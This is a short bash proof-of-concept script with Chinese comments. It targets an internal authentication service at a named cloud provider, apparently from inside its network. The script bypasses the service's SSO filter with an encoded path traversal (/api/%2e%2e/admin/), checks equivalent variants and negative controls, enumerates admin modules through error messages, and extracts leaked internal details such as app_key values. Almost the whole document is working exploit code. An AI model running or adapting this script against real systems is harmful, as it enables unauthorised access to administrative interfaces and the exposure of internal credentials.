#!/usr/bin/env bash
# 阿里云内网 Dauth 服务：Webx 路径穿越绕过 SSO 过滤器
# 前置：从 VPC 内可达目标 80；必须 --noproxy '*'
set -u
IP="${1:?usage: $0 <IP>   e.g. $0 100.100.36.35}"
C="curl -sS -m6 --noproxy '*'"

echo "== [1] 基线：/admin/login 应被 dauth SSO 302 =="
$C -i "http://$IP/admin/login" | head -20

echo
echo "== [2] 绕过：/api/%2e%2e/admin/ 应 200/5670 =="
$C -i "http://$IP/api/%2e%2e/admin/" | head -20

echo
echo "== [3] 等价变体 md5 比对（三点应完全一致）=="
for p in '/api/%2e%2e/admin/' '/api/%2e%2e/admin/index' '/api/%2e%2e/admin/index.htm'; do
  printf '%-30s ' "$p"
  $C "http://$IP$p" | tee /tmp/body.$$ | md5sum | awk '{print $1, "(" length($0) ")"}'
  echo "    size=$(wc -c < /tmp/body.$$)"
done
rm -f /tmp/body.$$

echo
echo "== [4] 阴性对照：%2f 变体应 400/0 =="
for p in '/api/..%2fadmin/' '/api/%2e%2e%2fadmin/'; do
  printf '%-24s ' "$p"
  $C -o /dev/null -w '%{http_code} %{size_download}\n' "http://$IP$p"
done

echo
echo "== [5] screen/module 枚举 oracle（404 栈回带 module 名）=="
for m in login app self selfServe main logout; do
  printf 'screen %-10s ' "$m"
  $C -o /tmp/m.$$ -w '%{http_code} %{size_download}\n' "http://$IP/api/%2e%2e/admin/$m"
  grep -oE 'Could not find screen module: [A-Za-z0-9_.]+|Could not find template "[^"]+"' /tmp/m.$$ | head -2
done
rm -f /tmp/m.$$

echo
echo "== [6] 顺带泄露的内部信息（从 302 Location / 404 栈里取）=="
$C -i "http://$IP/admin/" | grep -iE '^location|app_key'
